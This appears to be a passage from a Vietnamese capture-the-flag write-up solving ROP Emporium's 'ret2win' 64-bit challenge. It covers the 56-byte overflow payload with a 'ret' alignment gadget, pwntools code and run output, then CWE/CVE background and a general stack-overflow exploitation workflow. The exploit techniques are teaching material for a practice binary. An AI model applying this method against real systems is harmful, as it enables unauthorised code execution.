`p64(x)` của pwntools đóng gói số 64-bit theo little-endian, nên `p64(0x400756)` cho ra đúng 8 byte `56 07 40 00 00 00 00 00`. Payload dài đúng **56 byte** — khớp chính xác giới hạn `read(0, buf, 0x38)`. Dùng `sendline` sẽ thêm một byte `\n` ở offset 56, nhưng `read` đã đọc đủ 56 byte nên byte đó còn nằm lại trong stdin, không được ghi vào stack.

Điểm hay của challenge này: `read` chỉ cho 56 byte, vừa đủ cho 40 byte đệm + 8 byte gadget `ret` + 8 byte `ret2win`; không dư byte nào. Nếu không cần căn stack thì chỉ tốn 48 byte, nhưng khi đó `system()` sẽ crash.

### Luồng thực thi sau khi tràn

1. `read(0, buf, 0x38)` copy 56 byte từ stdin vào stack bắt đầu từ `rbp - 0x20`.
2. `puts("Thank you!")` chạy xong; `pwnme` chạy `leave`: `mov rsp, rbp; pop rbp` (saved RBP thành `0x4141414141414141`), RSP trỏ vào saved RIP ở offset 40.
3. `ret` của `pwnme` lấy 8 byte tại offset 40 nạp vào RIP: RIP = `0x40053e` (gadget `ret`), RSP tăng thêm 8 → trỏ vào offset 48.
4. Gadget `ret` lấy tiếp 8 byte tại offset 48 nạp vào RIP: RIP = `0x400756` (`ret2win`), RSP tăng thêm 8 → trỏ vào return address gốc của `main` trong libc (vùng offset 56 chưa bị `read` ghi vì đã hết 56 byte).
5. `ret2win()` chạy: `puts("Well done! Here's your flag:")`, `mov edi, 0x400943` (địa chỉ `"/bin/cat flag.txt"`), gọi `system@plt` → in flag.
6. `ret2win` kết thúc bằng `pop rbp; ret`: `ret` lấy return address gốc của `main` (ở offset 56, còn nguyên) và quay về libc → chương trình thoát sạch với exit code 0, bỏ qua dòng `"Exiting"` của `main`.

### Vì sao phải thêm một `ret` gadget?

Như đã nhắc ở phần stack alignment: ABI yêu cầu lúc vào hàm `RSP % 16 == 8`. Nếu bỏ `p64(ret)` mà để saved RIP = `ret2win` luôn (payload 48 byte), chương trình vẫn điều khiển được RIP nhưng sẽ in được mỗi dòng `"Well done! Here's your flag:"` rồi chết với `SIGSEGV` bên trong `system()` ở một lệnh `movaps` — không ra flag.

Bảng theo dõi RSP trong `pwnme`:

| Thời điểm | RSP mod 16 |
| --- | --- |
| Vào `pwnme` (ngay sau `call`) | 8 |
| Sau `push rbp` | 0 |
| Sau `sub rsp, 0x20` | 0 |
| Sau `leave` (`pop rbp`) | 8 |
| Sau `ret` nếu nhảy thẳng vào `ret2win` | 0 → sai, ABI cần 8 tại entry của hàm |
| `ret` → gadget `ret` → `ret2win` | 8 → đúng |

Ở bước 2, sau khi `pop rbp`, RSP trỏ vào saved RIP và đang có `RSP % 16 == 8`; lệnh `ret` của `pwnme` pop saved RIP nên RSP trở thành `0 mod 16`. Nhảy thẳng vào `ret2win` nghĩa là `ret2win` bắt đầu với RSP sai alignment; bên trong `ret2win`, `system()` dùng lệnh SSE (`movaps`) đòi hỏi địa chỉ 16-byte aligned nên crash.

Thêm một gadget `ret` (chỉ gồm instruction `ret`, trong binary ở `0x40053e`) vào giữa sẽ tốn thêm 8 byte trên stack, đưa `RSP % 16` về 8 khi vào `ret2win`. Đây là lý do các write-up ret2win 64-bit hay có dòng `payload += p64(ret)` trước `p64(ret2win)`.

Có thể tìm gadget `ret` bằng `ROPgadget` hoặc pwntools:

```python
ret = ROP(elf).find_gadget(["ret"]).address
# or: ROPgadget --binary ret2win | grep " : ret$"
```

### Chạy thử

Chạy local trong thư mục có `flag.txt` (file flag mẫu đi kèm binary):

```text
$ python3 solve.py
[+] Starting local process './ret2win': pid 1234
ret2win by ROP Emporium
x86_64

For my first trick, I will attempt to fit 56 bytes of user input into 32 bytes of stack buffer!
What could possibly go wrong?
You there, may I have your input please? And don't worry about null bytes, we're using read()!

> Thank you!
Well done! Here's your flag:
ROPE{a_placeholder_32byte_flag!}
[*] Process './ret2win' stopped with exit code 0
```

Với payload thiếu `ret` (chỉ 48 byte: 40 byte `A` + `p64(ret2win)`), output dừng ở:

```text
> Thank you!
Well done! Here's your flag:
```

rồi process chết với `SIGSEGV` (exit code `-11`), đúng như dự đoán về alignment.

Khi gửi remote, đổi `process("./ret2win")` thành:

```python
io = remote("host", 1337)
```

Chạy local trước để chắc offset và payload đúng, sau đó mới bắn remote.

### Dùng `flat` cho gọn

pwntools có hàm `flat` tự động điền khoảng trống giữa các offset:

```python
payload = flat({40: [ret, ret2win]})
```

`flat` sẽ lấp 40 byte đầu bằng pattern cyclic rồi ghi `ret` tại offset 40 và `ret2win` tại offset 48 — tổng cộng đúng 56 byte (nhớ đặt `context.binary = elf` để `flat` dùng word size 8 byte). Cách viết thủ công `b"A"*40 + p64(ret) + p64(ret2win)` dễ đọc hơn khi mới làm quen; `flat` tiện khi cần ghi nhiều mốc offset khác nhau.

## Kiến thức thêm: CWE và CVE

Sau khi đã hiểu cơ chế, hai khái niệm hay gặp trong advisory/CTF write-up:

- **CWE (Common Weakness Enumeration)** là danh mục phân loại **kiểu điểm yếu/lỗi** trong phần mềm. Ví dụ CWE-121 mô tả *lớp lỗi* stack-based buffer overflow nói chung, áp dụng cho mọi chương trình mắc lỗi này.
- **CVE (Common Vulnerabilities and Exposures)** là mã định danh cho **một lỗ hổng cụ thể** trong một sản phẩm/phiên bản cụ thể, dạng `CVE-YYYY-NNNN`. Một CVE thường được gắn với một hoặc vài CWE và có điểm đánh giá mức độ nghiêm trọng (thường là CVSS).
- Nói ngắn gọn: **CWE là loại lỗi, CVE là một trường hợp lỗi cụ thể**. Một advisory có thể ghi kiểu: "CVE-2025-12345: stack-based buffer overflow in FooParser 1.2 (CWE-121) cho phép ghi ngoài biên và thực thi mã". Ở đây CVE-2025-12345 là bản ghi cụ thể, còn CWE-121 là phân loại kiểu lỗi.

Các CWE cùng họ hay đi kèm nhau:

| CWE | Tên | Đặc điểm nhận dạng |
| --- | --- | --- |
| CWE-121 | Stack-based Buffer Overflow | Ghi tràn biến cục bộ trên stack, đè saved RBP/canary/saved RIP (bài này) |
| CWE-122 | Heap-based Buffer Overflow | Ghi tràn vùng nhớ cấp phát bằng `malloc`/`new` trên heap |
| CWE-120 | Buffer Copy without Checking Size of Input | Copy không kiểm tra kích thước, thường là nguyên nhân gốc của CWE-121/122 |
| CWE-787 | Out-of-bounds Write | Nhóm chung cho ghi ngoài biên mảng/đối tượng |
| CWE-119 | Improper Restriction of Operations within the Bounds of a Memory Buffer | Nhóm cha rộng nhất của các lỗi buffer |
| CWE-190 | Integer Overflow or Wraparound | Tràn số nguyên khi tính kích thước hoặc offset, dẫn tới cấp phát/kiểm tra thiếu |
| CWE-193 | Off-by-one Error | Sai lệch đúng 1 byte, ví dụ ghi `\0` vượt mảng một byte |
| CWE-134 | Use of Externally-Controlled Format String | Đưa input người dùng vào format của `printf`, `sprintf`, ... |
| CWE-416 | Use After Free | Dùng con trỏ sau khi vùng nhớ đã `free`, thường gặp trên heap |
| CWE-676 | Use of Potentially Dangerous Function | Dùng hàm dễ gây lỗi như `gets`, `strcpy`, `sprintf`; `read` không "độc" nhưng dùng sai kích thước vẫn thành CWE-121 |

Với lỗi tràn stack trong bài, CWE-121 là mã sát nhất; CWE-120 mô tả hành vi copy vượt kích thước; CWE-787 mô tả việc ghi ra ngoài đối tượng `name`; còn CWE-119 là lớp phân loại chung.

## Tóm tắt quy trình

1. Chạy `file` và `checksec` để biết kiến trúc, canary, NX, PIE, RELRO.
2. Dùng `nm`/`strings` hoặc đọc source/disassembly để tìm hàm nhập dữ liệu (`read`, `gets`, `fgets`, ...), vùng đệm trên stack (`lea rax, [rbp - X]`) và hàm đích (như `ret2win`).
3. Tính offset tới saved RIP: `X + 8`; nếu có canary nằm giữa thì cộng thêm 8 (và kiểm tra padding thực tế trên disassembly). Xác nhận lại bằng `cyclic` + GDB.
4. Chọn mục tiêu: nếu có hàm `ret2win` và no PIE thì nhảy thẳng vào đó; NX bật vẫn ổn vì chỉ nhảy vào code có sẵn; nếu canary bật phải tính thêm bước leak/bypass; nếu PIE bật phải leak base.
5. Ghép payload bằng pwntools, nhớ căn `RSP % 16 == 8` bằng `ret` gadget trước khi vào hàm gọi libc như `system`, và chú ý giới hạn số byte mà hàm nhập cho phép.
6. Chạy local kiểm tra, sau đó đổi sang `remote(host, port)` để lấy flag.

## Luyện tập

- [pwnable.kr - bof](https://pwnable.kr/play.php): bài tràn stack kinh điển trên 32-bit (ghi đè tham số hàm thay vì return address).
- [picoCTF - buffer overflow 0/1/2](https://picoctf.org/): các bài nhập môn stack overflow trên 32/64-bit.
- [ROP Emporium - split](https://ropemporium.com/challenge/split.html): bài tiếp theo sau `ret2win`, cần điều khiển thêm tham số qua gadget `pop rdi; ret`.

## Tham khảo

- [ROP Emporium - ret2win](https://ropemporium.com/challenge/ret2win.html)
- [ROP Emporium - ret2win x86_64 binary](https://ropemporium.com/binary/ret2win.zip)
- [CWE-121: Stack-based Buffer Overflow](https://cwe.mitre.org/data/definitions/121.html)
- [CWE-120: Buffer Copy without Checking Size of Input](https://cwe.mitre.org/data/definitions/120.html)
- [CWE-787: Out-of-bounds Write](https://cwe.mitre.org/data/definitions/787.html)
- [System V Application Binary Interface (AMD64)](https://gitlab.com/x86-psABIs/x86-64-ABI)
- [pwntools - ELF](https://docs.pwntools.com/en/stable/elf/elf.html)
- [pwntools - ROP](https://docs.pwntools.com/en/stable/rop/rop.html)
- [GDB Documentation](https://sourceware.org/gdb/documentation/)
